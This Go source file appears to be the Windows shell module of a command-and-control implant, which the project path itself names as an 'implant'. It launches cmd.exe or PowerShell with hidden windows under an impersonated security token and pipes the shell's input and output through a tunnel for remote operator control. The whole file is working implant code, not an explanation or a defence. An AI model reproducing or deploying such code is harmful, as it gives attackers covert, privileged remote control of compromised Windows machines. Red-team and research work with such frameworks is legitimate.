package shell


import (
	"log"

	"context"
	"github.com/cryptdefender3232/phantom/implant/phantom/priv"
	"golang.org/x/sys/windows"
	"os/exec"
	"syscall"
)

var (
	commandPrompt = []string{"C:\\Windows\\System32\\cmd.exe"}
	powerShell    = []string{
		"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
		"-NoExit",
		"-Command", "[Console]::OutputEncoding=[Text.UTF8Encoding]::UTF8",
	}
)

func GetSystemShellPath(path string) []string {
	if exists(path) {
		return []string{path}
	}
	if exists(powerShell[0]) {
		return powerShell
	}
	return commandPrompt
}

func Start(command string) error {
	cmd := exec.Command(command)
	cmd.SysProcAttr = &windows.SysProcAttr{
		Token:      syscall.Token(priv.CurrentToken),
		HideWindow: true,
	}
	return cmd.Start()
}

func StartInteractive(tunnelID uint64, command []string, _ bool, _, _ uint16) (*Shell, error) {
	return pipedShell(tunnelID, command)
}

func pipedShell(tunnelID uint64, command []string) (*Shell, error) {
	log.Printf("[shell] %s", command)

	ctx, cancel := context.WithCancel(context.Background())

	cmd := exec.CommandContext(ctx, command[0], command[1:]...)
	cmd.SysProcAttr = &windows.SysProcAttr{
		Token:      syscall.Token(priv.CurrentToken),
		HideWindow: true,
	}
	stdin, err := cmd.StdinPipe()
	if err != nil {
		log.Printf("[shell] stdin pipe failed\n")
		cancel()
		return nil, err
	}
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		log.Printf("[shell] stdout pipe failed\n")
		cancel()
		return nil, err
	}

	stderr, err := cmd.StderrPipe()
	if err != nil {
		log.Printf("[shell] stderr pipe failed\n")
		cancel()
		return nil, err
	}

	err = cmd.Start()

	return &Shell{
		ID:      tunnelID,
		Command: cmd,
		Stdout:  stdout,
		Stdin:   stdin,
		Stderr:  stderr,
		Cancel:  cancel,
	}, err
}
